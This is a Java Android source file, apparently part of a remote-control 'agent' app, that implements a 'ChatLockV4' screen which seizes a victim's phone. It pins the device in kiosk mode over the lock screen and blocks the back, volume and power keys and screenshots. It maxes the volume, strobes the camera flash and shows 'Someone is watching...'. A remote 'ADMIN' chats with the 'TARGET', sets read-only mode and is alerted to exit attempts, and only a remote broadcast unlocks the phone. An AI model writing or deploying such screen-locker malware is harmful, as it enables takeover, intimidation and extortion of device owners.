package com.ezax.agent;

import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.hardware.camera2.CameraManager;
import android.media.AudioAttributes;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.media.RingtoneManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.provider.Settings;
import android.text.TextUtils;
import android.util.Base64;
import android.util.Log;
import android.view.KeyEvent;
import android.view.LayoutInflater;
import android.view.View;
import android.view.WindowManager;
import android.widget.EditText;
import android.widget.ImageButton;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class ChatLockV4Activity extends Activity {
    private static final String TAG = "ChatLockV4";
    public static ChatLockV4Activity instance;
    private static final int REQ_PICK_IMAGE = 5001;

    private String pesanAwal = "Someone is watching...";
    private boolean readonly = false;
    private boolean kiosk = true, blockBack = true, blockVol = true, blockPower = true, blockScreenshot = true;
    private int maxExit = 3;
    private boolean soundOn = false, volOn = false, vibrateOn = false, strobeOn = false;
    private int exitCount = 0;
    private boolean pickingImage = false;
    private boolean finishingUnlock = false;

    private LinearLayout chatContainer;
    private ScrollView chatScroll;
    private TextView tvIdle;
    private EditText etInput;
    private ImageButton btnSend, btnClip;
    private View btnMenuDummy;

    private Vibrator vibrator;
    private Handler strobeHandler;
    private Runnable strobeRunnable;
    private CameraManager cameraManager;
    private String torchId;

    private BroadcastReceiver unlockReceiver = new BroadcastReceiver() {
        @Override
        public void onReceive(Context context, Intent intent) {
            finishAndUnlock();
        }
    };

    private String getWebDeviceId() {
        String id = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
        if (id == null || id.isEmpty()) id = "unknown";
        return "HP-" + id.substring(0, Math.min(id.length(), 8));
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        instance = this;
        setContentView(R.layout.activity_chat_lock_v4);

        Intent intent = getIntent();
        pesanAwal = intent.getStringExtra("PESAN_AWAL") != null ? intent.getStringExtra("PESAN_AWAL") : "Someone is watching...";
        readonly = intent.getBooleanExtra("READONLY", false);
        kiosk = intent.getBooleanExtra("KIOSK", true);
        blockBack = intent.getBooleanExtra("BLOCKBACK", true);
        blockVol = intent.getBooleanExtra("BLOCKVOL", true);
        blockPower = intent.getBooleanExtra("BLOCKPOWER", true);
        blockScreenshot = intent.getBooleanExtra("BLOCKSCREENSHOT", true);
        maxExit = intent.getIntExtra("MAX_EXIT", 3);
        soundOn = intent.getBooleanExtra("SOUND", false);
        volOn = intent.getBooleanExtra("VOL", false);
        vibrateOn = intent.getBooleanExtra("VIBRATE", false);
        strobeOn = intent.getBooleanExtra("STROBE", false);

        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD);
        if (blockScreenshot) {
            getWindow().addFlags(WindowManager.LayoutParams.FLAG_SECURE);
        }

        chatContainer = findViewById(R.id.chat_container);
        chatScroll = findViewById(R.id.chat_scroll);
        tvIdle = findViewById(R.id.tv_idle);
        etInput = findViewById(R.id.et_chat_input);
        btnSend = findViewById(R.id.btn_chat_send);
        btnClip = findViewById(R.id.btn_chat_clip);
        btnMenuDummy = findViewById(R.id.btn_chat_menu);

        tvIdle.setText(pesanAwal);

        if (readonly) {
            etInput.setEnabled(false);
            btnSend.setEnabled(false);
            btnClip.setEnabled(false);
            etInput.setHint("Read-only");
        }

        btnSend.setOnClickListener(v -> sendTextMessage());
        btnClip.setOnClickListener(v -> pickImage());
        btnMenuDummy.setOnClickListener(v -> { });

        if (kiosk && Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            try {
                startLockTask();
            } catch (Exception e) {
                Log.e(TAG, "kiosk err", e);
            }
        }

        IntentFilter f = new IntentFilter("UNLOCK_SCREEN_ACTION");
        if (Build.VERSION.SDK_INT >= 33) {
            registerReceiver(unlockReceiver, f, Context.RECEIVER_NOT_EXPORTED);
        } else {
            registerReceiver(unlockReceiver, f);
        }

        applyToggles();
        SocketManager.ensureV4Listeners();
    }

    private void applyToggles() {
        try {
            if (volOn) {
                AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                if (am != null) {
                    am.setStreamVolume(AudioManager.STREAM_MUSIC, am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "vol err", e);
        }

        try {
            if (vibrateOn) {
                vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
            }
        } catch (Exception e) {
            Log.e(TAG, "vibrate err", e);
        }

        try {
            if (strobeOn) {
                cameraManager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
                if (cameraManager != null) {
                    String[] ids = cameraManager.getCameraIdList();
                    if (ids.length > 0) {
                        torchId = ids[0];
                        strobeHandler = new Handler(Looper.getMainLooper());
                        strobeRunnable = new Runnable() {
                            boolean on = false;

                            @Override
                            public void run() {
                                try {
                                    on = !on;
                                    cameraManager.setTorchMode(torchId, on);
                                } catch (Exception e) {
                                }
                                strobeHandler.postDelayed(this, 200);
                            }
                        };
                        strobeHandler.post(strobeRunnable);
                    }
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "strobe err", e);
        }
    }

    private void sendTextMessage() {
        if (readonly) return;
        String text = etInput.getText().toString().trim();
        if (TextUtils.isEmpty(text)) return;
        etInput.setText("");
        addBubbleTarget(text);
        try {
            JSONObject j = new JSONObject();
            j.put("device_id", getWebDeviceId());
            j.put("sender", "target");
            j.put("type", "text");
            j.put("text", text);
            j.put("ts", System.currentTimeMillis());
            SocketManager.emitChatV4KeWeb(j);
        } catch (Exception e) {
            Log.e(TAG, "send err", e);
        }
    }

    private void pickImage() {
        if (readonly) return;
        try {
            Intent i = new Intent(Intent.ACTION_GET_CONTENT);
            i.setType("image/*");
            pickingImage = true;
            startActivityForResult(Intent.createChooser(i, "Pilih gambar"), REQ_PICK_IMAGE);
        } catch (Exception e) {
            pickingImage = false;
            Log.e(TAG, "pick err", e);
        }
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        pickingImage = false;
        if (requestCode == REQ_PICK_IMAGE && resultCode == RESULT_OK && data != null && data.getData() != null) {
            handlePickedImage(data.getData());
        }
    }

    private void handlePickedImage(Uri uri) {
        try {
            Bitmap src = BitmapFactory.decodeStream(getContentResolver().openInputStream(uri));
            if (src == null) return;
            int maxDim = 1024;
            int w = src.getWidth(), h = src.getHeight();
            if (w > maxDim || h > maxDim) {
                if (w > h) {
                    h = Math.round(h * (float) maxDim / w);
                    w = maxDim;
                } else {
                    w = Math.round(w * (float) maxDim / h);
                    h = maxDim;
                }
                Bitmap scaled = Bitmap.createScaledBitmap(src, w, h, true);
                src.recycle();
                src = scaled;
            }
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            src.compress(Bitmap.CompressFormat.JPEG, 70, bos);
            byte[] bytes = bos.toByteArray();
            String b64 = Base64.encodeToString(bytes, Base64.NO_WRAP);

            addBubbleTargetImage(src);

            JSONObject j = new JSONObject();
            j.put("device_id", getWebDeviceId());
            j.put("sender", "target");
            j.put("type", "image");
            j.put("image_b64", b64);
            j.put("ts", System.currentTimeMillis());
            SocketManager.emitChatV4KeWeb(j);
        } catch (Exception e) {
            Log.e(TAG, "img err", e);
        }
    }

    public void onIncomingChat(JSONObject data) {
        if (data == null) return;
        final String text = data.optString("text", "");
        runOnUiThread(() -> {
            addBubbleAdmin(text);
            playPing();
        });
    }

    public void onIncomingControl(JSONObject data) {
        if (data == null) return;
        runOnUiThread(() -> {
            readonly = data.optBoolean("readonly", readonly);
            etInput.setEnabled(!readonly);
            btnSend.setEnabled(!readonly);
            btnClip.setEnabled(!readonly);
            etInput.setHint(readonly ? "Read-only" : "Ketik pesan...");
        });
    }

    private void addBubbleAdmin(String text) {
        View v = LayoutInflater.from(this).inflate(R.layout.item_chat_bubble_admin, chatContainer, false);
        ((TextView) v.findViewById(R.id.tv_bubble_label)).setText("👑 ADMIN");
        ((TextView) v.findViewById(R.id.tv_bubble_text)).setText(text);
        ((TextView) v.findViewById(R.id.tv_bubble_time)).setText(nowTime());
        chatContainer.addView(v);
        tvIdle.setVisibility(View.GONE);
        scrollToBottom();
    }

    private void addBubbleTarget(String text) {
        View v = LayoutInflater.from(this).inflate(R.layout.item_chat_bubble_target, chatContainer, false);
        ((TextView) v.findViewById(R.id.tv_bubble_label)).setText("🎯 TARGET");
        ((TextView) v.findViewById(R.id.tv_bubble_text)).setText(text);
        ((TextView) v.findViewById(R.id.tv_bubble_time)).setText(nowTime());
        chatContainer.addView(v);
        tvIdle.setVisibility(View.GONE);
        scrollToBottom();
    }

    private void addBubbleTargetImage(Bitmap bmp) {
        View v = LayoutInflater.from(this).inflate(R.layout.item_chat_bubble_target, chatContainer, false);
        ((TextView) v.findViewById(R.id.tv_bubble_label)).setText("🎯 TARGET");
        ImageView iv = v.findViewById(R.id.iv_bubble_image);
        iv.setVisibility(View.VISIBLE);
        iv.setImageBitmap(bmp);
        TextView tv = v.findViewById(R.id.tv_bubble_text);
        tv.setVisibility(View.GONE);
        ((TextView) v.findViewById(R.id.tv_bubble_time)).setText(nowTime());
        chatContainer.addView(v);
        tvIdle.setVisibility(View.GONE);
        scrollToBottom();
    }

    private void scrollToBottom() {
        chatScroll.post(() -> chatScroll.fullScroll(View.FOCUS_DOWN));
    }

    private String nowTime() {
        return new SimpleDateFormat("HH:mm", Locale.getDefault()).format(new Date());
    }

    private void playPing() {
        try {
            if (soundOn) {
                Uri uri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_NOTIFICATION);
                if (uri == null) uri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM);
                if (uri != null) {
                    MediaPlayer mp = new MediaPlayer();
                    mp.setAudioAttributes(new AudioAttributes.Builder()
                            .setUsage(AudioAttributes.USAGE_NOTIFICATION)
                            .setContentType(AudioAttributes.CONTENT_TYPE_SONIFICATION)
                            .build());
                    mp.setDataSource(this, uri);
                    mp.prepare();
                    mp.start();
                    mp.setOnCompletionListener(m -> {
                        try { m.release(); } catch (Exception e) {}
                    });
                }
            }
            if (vibrateOn && vibrator != null) {
                if (Build.VERSION.SDK_INT >= 26) {
                    vibrator.vibrate(VibrationEffect.createOneShot(250, VibrationEffect.DEFAULT_AMPLITUDE));
                } else {
                    vibrator.vibrate(250);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "ping err", e);
        }
    }

    private void registerExitAttempt() {
        exitCount++;
        if (exitCount >= maxExit) {
            try {
                JSONObject j = new JSONObject();
                j.put("device_id", getWebDeviceId());
                j.put("attempt", exitCount);
                SocketManager.emitV4ExitAttempt(j);
            } catch (Exception e) {
                Log.e(TAG, "exit emit err", e);
            }
        }
    }

    @Override
    public void onBackPressed() {
        registerExitAttempt();
        if (blockBack) return;
        moveTaskToBack(true);
    }

    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        if (blockVol && (keyCode == KeyEvent.KEYCODE_VOLUME_UP || keyCode == KeyEvent.KEYCODE_VOLUME_DOWN)) {
            return true;
        }
        if (blockPower && keyCode == KeyEvent.KEYCODE_POWER) {
            return true;
        }
        return super.onKeyDown(keyCode, event);
    }

    private void finishAndUnlock() {
        finishingUnlock = true;
        try {
            if (kiosk) stopLockTask();
        } catch (Exception e) {}
        finish();
    }

    public static boolean finishIfRunning() {
        if (instance != null) {
            instance.runOnUiThread(() -> instance.finishAndUnlock());
            return true;
        }
        return false;
    }

    public boolean isBlockVol() { return blockVol; }
    public boolean isBlockPower() { return blockPower; }
    public boolean isBlockBack() { return blockBack; }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (instance == this) instance = null;
        try { unregisterReceiver(unlockReceiver); } catch (Exception e) {}
        try { if (vibrator != null) vibrator.cancel(); } catch (Exception e) {}
        try {
            if (strobeHandler != null && strobeRunnable != null) strobeHandler.removeCallbacks(strobeRunnable);
        } catch (Exception e) {}
        try {
            if (cameraManager != null && torchId != null) cameraManager.setTorchMode(torchId, false);
        } catch (Exception e) {}
    }
}
